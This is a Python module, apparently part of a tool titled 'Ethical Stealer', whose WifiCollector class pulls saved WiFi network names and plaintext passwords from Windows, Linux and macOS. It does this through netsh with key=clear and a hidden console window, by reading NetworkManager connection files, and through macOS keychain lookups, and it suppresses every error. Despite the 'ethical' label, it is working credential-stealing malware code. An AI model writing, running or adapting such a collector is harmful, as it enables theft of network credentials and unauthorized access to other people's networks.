"""
Ethical Stealer - Coletor de WiFi
===================================
Coleta redes WiFi salvas e senhas.
"""

import platform
import subprocess
import re
from typing import Dict, Any, List
from datetime import datetime


class WifiCollector:
    """Coleta credenciais WiFi salvas."""
    
    def __init__(self):
        self.data = {}
        self.os_type = platform.system().lower()
    
    def collect(self) -> Dict[str, Any]:
        """Coleta redes WiFi salvas."""
        self.data = {
            "timestamp": datetime.now().isoformat(),
            "os": self.os_type,
            "networks": [],
            "total_count": 0
        }
        
        if self.os_type == "windows":
            self.data["networks"] = self._get_windows_wifi()
        elif self.os_type == "linux":
            self.data["networks"] = self._get_linux_wifi()
        elif self.os_type == "darwin":
            self.data["networks"] = self._get_macos_wifi()
        
        self.data["total_count"] = len(self.data["networks"])
        return self.data
    
    def _get_windows_wifi(self) -> List[Dict[str, str]]:
        """Obtém redes WiFi salvas no Windows."""
        networks = []
        
        try:
            result = subprocess.run(
                ["netsh", "wlan", "show", "profiles"],
                capture_output=True, text=True, timeout=30,
                creationflags=subprocess.CREATE_NO_WINDOW if hasattr(subprocess, 'CREATE_NO_WINDOW') else 0
            )
            
            if result.returncode != 0:
                return networks
            
            profile_names = re.findall(r"All User Profile\s*:\s*(.+)", result.stdout)
            
            for profile_name in profile_names:
                profile_name = profile_name.strip()
                network_info = {
                    "ssid": profile_name,
                    "password": "",
                    "security": "Unknown",
                    "connected": False
                }
                
                try:
                    detail_result = subprocess.run(
                        ["netsh", "wlan", "show", "profile", f"name={profile_name}", "key=clear"],
                        capture_output=True, text=True, timeout=10,
                        creationflags=subprocess.CREATE_NO_WINDOW if hasattr(subprocess, 'CREATE_NO_WINDOW') else 0
                    )
                    
                    if detail_result.returncode == 0:
                        password_match = re.search(r"Key Content\s*:\s*(.+)", detail_result.stdout)
                        if password_match:
                            network_info["password"] = password_match.group(1).strip()
                        
                        security_match = re.search(r"Authentication\s*:\s*(.+)", detail_result.stdout)
                        if security_match:
                            network_info["security"] = security_match.group(1).strip()
                        
                        connection_match = re.search(r"Connection mode\s*:\s*(.+)", detail_result.stdout)
                        if connection_match:
                            network_info["connection_mode"] = connection_match.group(1).strip()
                except:
                    pass
                
                networks.append(network_info)
        except Exception as e:
            pass
        
        return networks
    
    def _get_linux_wifi(self) -> List[Dict[str, str]]:
        """Obtém redes WiFi salvas no Linux."""
        networks = []
        
        nm_path = "/etc/NetworkManager/system-connections"
        
        try:
            import os
            
            if os.path.exists(nm_path):
                for filename in os.listdir(nm_path):
                    filepath = os.path.join(nm_path, filename)
                    
                    try:
                        with open(filepath, 'r') as f:
                            content = f.read()
                        
                        network_info = {
                            "ssid": filename.replace('.nmconnection', ''),
                            "password": "",
                            "security": "Unknown",
                            "connected": False
                        }
                        
                        ssid_match = re.search(r"ssid=(.+)", content)
                        if ssid_match:
                            network_info["ssid"] = ssid_match.group(1).strip()
                        
                        psk_match = re.search(r"psk=(.+)", content)
                        if psk_match:
                            network_info["password"] = psk_match.group(1).strip()
                        
                        if "key-mgmt=wpa-psk" in content:
                            network_info["security"] = "WPA-PSK"
                        elif "key-mgmt=wpa-eap" in content:
                            network_info["security"] = "WPA-Enterprise"
                        elif "key-mgmt=none" in content:
                            network_info["security"] = "Open"
                        
                        networks.append(network_info)
                    except PermissionError:
                        network_info = {
                            "ssid": filename.replace('.nmconnection', ''),
                            "password": "[Requires root]",
                            "security": "Unknown",
                            "connected": False
                        }
                        networks.append(network_info)
                    except:
                        continue
        except Exception as e:
            pass
        
        if not networks:
            try:
                result = subprocess.run(
                    ["nmcli", "-t", "-f", "NAME,TYPE", "connection", "show"],
                    capture_output=True, text=True, timeout=10
                )
                
                if result.returncode == 0:
                    for line in result.stdout.strip().split('\n'):
                        parts = line.split(':')
                        if len(parts) >= 2 and parts[1] == '802-11-wireless':
                            ssid = parts[0]
                            
                            try:
                                pwd_result = subprocess.run(
                                    ["nmcli", "-s", "-g", "802-11-wireless-security.psk", 
                                     "connection", "show", ssid],
                                    capture_output=True, text=True, timeout=5
                                )
                                password = pwd_result.stdout.strip() if pwd_result.returncode == 0 else ""
                            except:
                                password = ""
                            
                            networks.append({
                                "ssid": ssid,
                                "password": password or "[Hidden/Requires root]",
                                "security": "Unknown",
                                "connected": False
                            })
            except:
                pass
        
        return networks
    
    def _get_macos_wifi(self) -> List[Dict[str, str]]:
        """Obtém redes WiFi salvas no macOS."""
        networks = []
        
        try:
            result = subprocess.run(
                ["networksetup", "-listpreferredwirelessnetworks", "en0"],
                capture_output=True, text=True, timeout=10
            )
            
            if result.returncode == 0:
                lines = result.stdout.strip().split('\n')[1:]
                
                for line in lines:
                    ssid = line.strip()
                    if not ssid:
                        continue
                    
                    network_info = {
                        "ssid": ssid,
                        "password": "",
                        "security": "Unknown",
                        "connected": False
                    }
                    
                    try:
                        pwd_result = subprocess.run(
                            ["security", "find-generic-password", "-wa", ssid],
                            capture_output=True, text=True, timeout=5
                        )
                        if pwd_result.returncode == 0:
                            network_info["password"] = pwd_result.stdout.strip()
                        else:
                            network_info["password"] = "[Keychain access denied]"
                    except:
                        network_info["password"] = "[Unable to retrieve]"
                    
                    networks.append(network_info)
        except Exception as e:
            pass
        
        return networks
    
    def get_current_network(self) -> Dict[str, str]:
        """Obtém a rede WiFi atualmente conectada."""
        current = {
            "ssid": None,
            "connected": False
        }
        
        try:
            if self.os_type == "windows":
                result = subprocess.run(
                    ["netsh", "wlan", "show", "interfaces"],
                    capture_output=True, text=True, timeout=10,
                    creationflags=subprocess.CREATE_NO_WINDOW if hasattr(subprocess, 'CREATE_NO_WINDOW') else 0
                )
                if result.returncode == 0:
                    ssid_match = re.search(r"SSID\s*:\s*(.+)", result.stdout)
                    if ssid_match:
                        current["ssid"] = ssid_match.group(1).strip()
                        current["connected"] = True
            
            elif self.os_type == "linux":
                result = subprocess.run(
                    ["nmcli", "-t", "-f", "active,ssid", "dev", "wifi"],
                    capture_output=True, text=True, timeout=10
                )
                if result.returncode == 0:
                    for line in result.stdout.strip().split('\n'):
                        if line.startswith('yes:'):
                            current["ssid"] = line.split(':')[1]
                            current["connected"] = True
                            break
            
            elif self.os_type == "darwin":
                result = subprocess.run(
                    ["/System/Library/PrivateFrameworks/Apple80211.framework/Versions/Current/Resources/airport", "-I"],
                    capture_output=True, text=True, timeout=10
                )
                if result.returncode == 0:
                    ssid_match = re.search(r"SSID:\s*(.+)", result.stdout)
                    if ssid_match:
                        current["ssid"] = ssid_match.group(1).strip()
                        current["connected"] = True
        except:
            pass
        
        return current
    
    def to_text(self) -> str:
        """Converte dados coletados para texto formatado."""
        if not self.data:
            self.collect()
        
        lines = [
            "=" * 50,
            "REDES WIFI SALVAS",
            "=" * 50,
            f"Coletado em: {self.data['timestamp']}",
            f"Sistema Operacional: {self.data['os']}",
            f"Total de Redes: {self.data['total_count']}",
            ""
        ]
        
        current = self.get_current_network()
        if current["connected"]:
            lines.extend([
                f"Conectado Atualmente: {current['ssid']}",
                ""
            ])
        
        if self.data['networks']:
            lines.extend([
                "--- Redes Salvas ---",
                f"{'SSID':<30} {'Segurança':<20} {'Senha':<40}",
                "-" * 90
            ])
            
            for network in self.data['networks']:
                password_display = network['password'] if network['password'] else "[Sem senha]"
                if len(password_display) > 4 and not password_display.startswith('['):
                    password_display = password_display[:2] + '*' * (len(password_display) - 4) + password_display[-2:]
                
                lines.append(
                    f"{network['ssid'][:29]:<30} {network['security'][:19]:<20} {password_display[:39]:<40}"
                )
        else:
            lines.append("Nenhuma rede WiFi salva encontrada.")
        
        lines.append("")
        return "\n".join(lines)


def collect_wifi() -> WifiCollector:
    """Função auxiliar para coletar informações de WiFi."""
    collector = WifiCollector()
    collector.collect()
    return collector
